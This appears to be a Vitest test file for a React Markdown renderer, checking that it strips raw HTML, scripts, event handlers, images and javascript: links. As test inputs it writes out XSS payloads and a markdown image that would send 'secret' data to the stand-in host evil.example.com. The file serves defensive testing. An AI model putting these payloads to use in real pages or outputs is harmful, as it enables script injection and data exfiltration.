import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { Markdown } from "./Markdown";

describe("Markdown", () => {
  it("renders formatting and code", () => {
    const { container } = render(<Markdown text={"**bold** and `code`\n\n- item"} />);
    expect(container.querySelector("strong")?.textContent).toBe("bold");
    expect(container.querySelector("code")?.textContent).toBe("code");
    expect(container.querySelector("li")?.textContent).toBe("item");
  });

  it("never renders raw HTML or scripts", () => {
    const { container } = render(<Markdown text={'<script>alert(1)</script><b onclick="x()">hi</b>'} />);
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("[onclick]")).toBeNull();
    expect(container.innerHTML).not.toContain("alert(1)");
  });

  it("never loads images", () => {
    const { container } = render(<Markdown text={"![leak](https://evil.example.com/x.png?data=secret)"} />);
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("[image: leak]");
    expect(container.innerHTML).not.toContain("evil.example.com");
  });

  it("drops javascript: links and opens others safely", () => {
    const { container } = render(<Markdown text={"[bad](javascript:alert(1)) [good](https://example.com)"} />);
    const links = [...container.querySelectorAll("a")];
    expect(links.some((a) => (a.getAttribute("href") ?? "").startsWith("javascript"))).toBe(false);
    const good = links.find((a) => a.textContent === "good");
    expect(good?.getAttribute("rel")).toBe("noopener noreferrer nofollow");
    expect(good?.getAttribute("target")).toBe("_blank");
  });
});
